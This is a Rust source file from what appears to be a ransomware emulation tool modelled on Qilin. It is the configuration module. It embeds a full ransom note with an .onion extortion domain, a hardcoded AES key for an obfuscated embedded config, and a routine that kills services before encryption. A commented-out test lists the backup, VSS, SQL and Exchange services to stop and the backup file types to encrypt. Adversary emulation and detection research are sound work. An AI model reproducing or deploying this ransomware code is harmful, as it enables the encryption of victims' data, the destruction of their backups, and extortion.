// Manages the ransomware configuration

use std::{collections::HashMap, error::Error, fmt};
use serde_json;

use encryptliterals::{esl, encrypt_asset};
use crate::encrypt::aes_decrypt;
use crate::impact::terminate_services;

pub struct Host {
    config: Config
}

#[derive(Debug, Default)]
#[cfg_attr(test, derive(serde::Serialize))]
pub struct Config {
	process_blacklist: Vec<String>,
	directory_blacklist: Vec<String>,
	file_blacklist: Vec<String>,
	file_extensions_blacklist: Vec<String>,
    services_blacklist: Vec<String>,
	directory_whitelist: Vec<String>,
	file_whitelist: Vec<String>,
	file_extensions_whitelist: Vec<String>,
	encrypted_extensions: String
}

impl Host {
    pub fn new(cfg: Config) -> Host {
        Host {
            config: cfg
        }
    }

    pub fn kill_services_for_encryption(&self) {
        terminate_services(&self.config.services_blacklist);
    }

    pub fn get_process_blacklist(&self) -> &Vec<String> {
        return &self.config.process_blacklist;
    }

    pub fn get_directory_blacklist(&self) -> &Vec<String> {
        return &self.config.directory_blacklist;
    }

    pub fn get_file_blacklist(&self) -> &Vec<String> {
        return &self.config.file_blacklist;
    }

    pub fn get_file_extensions_blacklist(&self) -> &Vec<String> {
        return &self.config.file_extensions_blacklist
    }

    pub fn get_services_blacklist(&self) -> &Vec<String> {
        return &self.config.services_blacklist;
    }

    pub fn get_directory_whitelist(&self) -> &Vec<String> {
        return &self.config.directory_whitelist;
    }

    pub fn get_file_whitelist(&self) -> &Vec<String> {
        return &self.config.file_whitelist;
    }

    pub fn get_file_extension_whitelist(&self) -> &Vec<String> {
        return &self.config.file_extensions_whitelist;
    }

    pub fn get_encrypted_extension(&self) -> String {
        return format!("{}", self.config.encrypted_extensions);
    }

    pub fn get_ransom_note_contents(&self) -> String{
        return format!("{}", esl!("-- Qilin \n\n\n\nYour network/system was encrypted. \nEncrypted files have new extension. \n\n\n-- Compromising and sensitive data \n\n\nWe have downloaded compromising and sensitive data from you system/network \n\nIf you refuse to communicate with us and we do not come to an agreement, your data will be published. \n\nData includes: \n- Employees personal data, CVs, DL , SSN. \n\n- Complete network map including credentials for local and remote services. \n\n- Financial information including clients data, bills, budgets, annual reports, bank statements. \n\n- Complete datagrams/schemas/drawings for manufacturing in solidworks format \n\n- And more... \n\n\n-- Warning \n\n\n1) If you modify files - our decrypt software won't able to recover data \n\n2) If you use third party software - you can damage/modify files (see item 1) \n\n3) You need cipher key / our decrypt software to restore you files. \n\n4) The police or authorities will not be able to help you get the cipher key. We encourage you to consider your decisions. \n\n-- Recovery \n\n\n\n1) Download tor browser: https://www.torproject.org/download/ \n\n2) Go to domain \n\n3) Enter credentials-- Credentials \nExtension: [snip] \nDomain: e3v6tjarcltwc4hdkn6fxnpkzq42ul7swf5cfqw6jzvic4577vxsxhid.onion \nlogin: [snip] \npassword:[snip]"));
    }
}


impl fmt::Display for Host {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{:?}", self.config)
    }
}     

impl fmt::Display for Config {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f, 
            "\n process_blacklist: {:?}\n directory_blacklist: {:?}\n file_blacklist: {:?}\n file_extensions_blacklist: {:?}\n services_blacklist: {:?}\n directory_whitelist: {:?}\n file_whitelist: {:?}\n file_extensions_whitelist: {:?}\n encrypted_extensions: {:?}\n",
            self.process_blacklist, self.directory_blacklist, self.file_blacklist, self.file_extensions_blacklist, self.services_blacklist, self.directory_whitelist, self.file_whitelist, self.file_extensions_whitelist, self.encrypted_extensions
        )
    }
}

// JSON string representing encrypted host config information taken from JSON config files.
// Make sure to change psexec_username and psexec_password according to your environment
#[cfg(not(test))]
encrypt_asset!("ENC_JSON_CONFIG", "config\\config.json", "dfe247077db49bb8cc28521287a4c1c48b55dbbd87c1c0cfb75fc60568619395");

#[cfg(test)]
encrypt_asset!("ENC_JSON_CONFIG", "config\\unit_test_config.json", "dfe247077db49bb8cc28521287a4c1c48b55dbbd87c1c0cfb75fc60568619395");

/*
 * parse_config:
 *      About:
 *          Decrypts and parses embedded JSON config and stores the data in a Config struct.
 *      Result:
 *          Config struct, otherwise Error
 *      MITRE ATT&CK Techniques:
 *          T1027.009: Obfuscated Files or Information: Embedded Payloads
 *          T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 */
pub fn parse_config() -> Result<Config, Box<dyn Error>> {
    let key = [
        0xdfu8,0xe2u8,0x47u8,0x07u8,0x7du8,0xb4u8,0x9bu8,0xb8u8,
        0xccu8,0x28u8,0x52u8,0x12u8,0x87u8,0xa4u8,0xc1u8,0xc4u8,
        0x8bu8,0x55u8,0xdbu8,0xbdu8,0x87u8,0xc1u8,0xc0u8,0xcfu8,
        0xb7u8,0x5fu8,0xc6u8,0x05u8,0x68u8,0x61u8,0x93u8,0x95u8
    ];
    let decrypted = aes_decrypt(ENC_JSON_CONFIG.to_vec(), key)?;
    let dec_cfg = str::from_utf8(&decrypted)?;
    let config_map: HashMap<String, serde_json::Value> = match serde_json::from_str(dec_cfg) {
        Ok(o) => o,
        Err(e) => {
            Err(format!("{}: {}", esl!("Failed to parse JSON config: "), e))?
        }
    };

    let parsed_config = Config {
        process_blacklist: match config_map.get("process_blacklist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for process_blacklist: "), e))?
                },
            },
            None => Vec::new(),
        },
        directory_blacklist: match config_map.get("directory_blacklist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for directory_blacklist: "), e))?
                },
            },
            None => Vec::new(),
        },
        file_blacklist: match config_map.get("file_blacklist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for file_blacklist: "), e))?
                },
            },
            None => Vec::new(),
        },
        file_extensions_blacklist: match config_map.get("file_extensions_blacklist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for file_extensions_blacklist: "), e))?
                },
            },
            None => Vec::new(),
        },
        services_blacklist: match config_map.get("services_blacklist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for services_blacklist: "), e))?
                },
            },
            None => Vec::new(),
        },
        directory_whitelist: match config_map.get("directory_whitelist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for directory_whitelist: "), e))?
                },
            },
            None => Vec::new(),
        },
        file_whitelist: match config_map.get("file_whitelist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for file_whitelist: "), e))?
                },
            },
            None => Vec::new(),
        },
        file_extensions_whitelist: match config_map.get("file_extensions_whitelist") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for file_extensions_whitelist: "), e))?
                },
            },
            None => Vec::new(),
        },
        encrypted_extensions: match config_map.get("encrypted_extensions") {
            Some(v) => match serde_json::from_value(v.clone()) {
                Ok(a) => a,
                Err(e) => {
                    Err(format!("{}{}", esl!("Invalid config format for encrypted extensions: "), e))?
                },
            },
            None => String::from(""),
        },
    };
    Ok(parsed_config)
}

// Unit tests commented out for public release due to encryption components.
/*
#[cfg(test)]
mod tests {
    use super::*;
    use regex::Regex;

    /// Test AES decryption
    #[test]
    fn test_aes_crypt() {
        let input:Vec<u8> = [
            0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,
            0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,0x00u8,
            0x3eu8,0xf7u8,0xb8u8,0xc0u8,0x08u8,0x23u8,0x77u8,0xddu8,
            0xb5u8,0xbbu8,0x4eu8,0xf2u8,0x5au8,0xc9u8,0x0fu8,0x17u8,
            0xdcu8,0x88u8,0xddu8,0xe0u8,0x30u8,0x96u8,0x58u8,0xa0u8,
            0x6du8,0x5eu8,0xf2u8,0xe4u8,0x9du8,0xbcu8,0x4cu8,0x74u8,
            0xdau8,0x56u8,0xecu8,0xb9u8,0x01u8,0x4eu8,0x71u8,0x9fu8,
            0xf2u8,0x1du8,0xfbu8,0x35u8,0x18u8,0x57u8,0xa2u8,0x28u8,
            0xdbu8,0xa1u8,0xbfu8,0xd5u8,0xe9u8,0xf6u8,0x40u8,0xd4u8,
            0xecu8,0x77u8,0x6bu8,0xb1u8,0x2eu8,0xbbu8,0x01u8,0x77u8,
            0x3bu8,0xcbu8,0xd9u8,0x92u8,0x36u8,0xceu8,0xcbu8,0x07u8,
            0x55u8,0xe2u8,0xb8u8,0x08u8,0xc0u8,0xd7u8,0xc0u8,0xceu8,
            0xcdu8,0xc9u8,0xc3u8,0xefu8,0xaeu8,0xa6u8,0xe1u8,0x35u8,
            0xbbu8,0x23u8,0x6fu8,0xd0u8,0x73u8,0x86u8,0xf3u8,0xecu8,
            0xdeu8,0x82u8,0x90u8,0xd6u8,0x00u8,0x65u8,0x22u8
        ].to_vec();
        let key = [1u8; 32];
        let dec = aes_decrypt(input, key).unwrap();
        let result = str::from_utf8(&dec).unwrap();
        let want = "Lorem ipsum dolor sit amet, consectetur adipiscing elit. Sed molestie tortor ac consequat sollicitudin.";
        assert_eq!(result, want);
    }

    /// Test that JSON can be decrypted and parsed into the Config struct and yield the same string via Serialize
    #[test]
    fn test_json_config() {
        // create regex that hits on all whitespace characters
        let re = Regex::new(r"\s").unwrap();

        // Decrypt and ingest JSON config
        let c = parse_config().unwrap();

        // Reserialize the JSON into a string
        let config = serde_json::to_string(&c).unwrap();

        // remove all whitespace
        let config_out = re.replace_all(&config, "");
        let want = re.replace_all(r#"
        {
            "process_blacklist": ["vmms", "vmwp", "vmcompute", "agntsvc", "dbeng50", "dbsnmp", "encsvc", "excel", "firefox", "infopath", "isqlplussvc", "sql", "msaccess", "mspub", "mydesktopqos", "mydesktopservice", "notepad", "ocautoupds", "ocomm", "ocssd", "onenote", "oracle", "outlook", "powerpnt", "sqbcoreservice", "steam", "synctime", "tbirdconfig", "thebat", "thunderbird", "visio", "winword", "wordpad", "xfssvccon", "bedbh", "vxmon", "benetns", "bengien", "pvlsvr", "beserver", "raw_agent_svc", "vsnapvss", "cagservice", "qbidpservice", "qbdbmgrn", "qbcfmonitorservice", "sap", "teamviewer_service", "teamviewer", "tv_w32", "tv_x64", "cvmountd", "cvd", "cvfwd", "cvods", "saphostexec", "saposcol", "sapstartsrv", "avagent", "avscc", "dellsystemdetect", "enterpriseclient", "veeamnfssvc", "veeamtransportsvc", "veeamdeploymentsvc", "mvdesktopservice"],
            "directory_blacklist": ["windows", "system volume information", "intel", "admin$", "ipc$", "sysvol", "netlogon", "$windows.~ws", "application data", "mozilla", "program files (x86)", "program files", "$windows.~bt", "msocache", "tor browser", "programdata", "boot", "config.msi", "google", "perflogs", "appdata", "windows.old", "appdata", "..", ".", "boot", "windows", "windows.old", "$recycle.bin", "admin$"],
            "file_blacklist": ["ransom.txt", "desktop.ini", "autorun.ini", "ntldr", "bootsect.bak", "thumbs.db", "boot.ini", "ntuser.dat", "iconcache.db", "bootfont.bin", "ntuser.ini", "ntuser.dat.log", "autorun.inf", "bootmgr", "bootmgr.efi", "bootmgfw.efi", "autorun.inf", "boot.ini", "bootfont.bin", "bootmgr", "bootmgr.efi", "bootmgfw.efi", "desktop.ini", "iconcache.db", "ntldr", "ntuser.dat", "ntuser.dat.log", "ntuser.ini", "thumbs.db", "bootsect.bak"],
            "file_extensions_blacklist": ["themepack", "nls", "diapkg", "msi", "lnk", "exe", "scr", "bat", "drv", "rtp", "msp", "prf", "msc", "ico", "key", "ocx", "diagcab", "diagcfg", "pdb", "wpx", "hlp", "icns", "rom", "dll", 
            "msstyles", "mod", "ps1", "ics", "hta", "bin", "cmd", "ani", "386", "lock", "cur", "idx", "sys", "com", "deskthemepack", "shs", "theme", "mpa", "nomedia", "spl", "cpl", "adv", "icl", "msu", "company_id"],
            "services_blacklist": ["vmms", "mepocs", "memtas", "veeam", "backup", "vss", "sql", "msexchange", "msexchange", "msexchange$", "wsbexchange", "pdvfsservice", "backupexecvssprovider", "backupexecagentaccelerator", "backupexecagentbrowser", "backupexecdivecimediaservice", "backupexecjobengine", "backupexecmanagementservice", "backupexecrpcservice", "gxblr", "gxvss", "gxclmgrs", "gxcvd", "gxcimgr", "gxmmm", "gxvsshwprov", "gxfwd", "sapservice", "sap", "sap$", "sapd$", "saphostcontrol", "saphostexec", "qbcfmonitorservice", "qbdbmgrn", "qbidpservice", "veeamnfssvc", "veeamdeploymentservice", "veeamtransportsvc", "vsnapvss", "acrsch2svc", "(.*?)sql(.*?)"],    
            "directory_whitelist": ["test dir1", "test dir2"],
            "file_whitelist": ["test file1", "test file2"],
            "file_extensions_whitelist": ["mdf", "ldf", "bak", "vib", "vbk", "vbm", "vrb", "vmdk", "abk", "bkz", "sqb", "trn", "backup", "bkup", "old", "tibx", "pfi", "pvhd", "pbf", "dim", "gho", "vpcbackup", "arc", "mtf", "bkf", "dr"],
            "encrypted_extensions": "07L03e8F93"
        }"#, "");
        assert_eq!(config_out, want);
    }
}
*/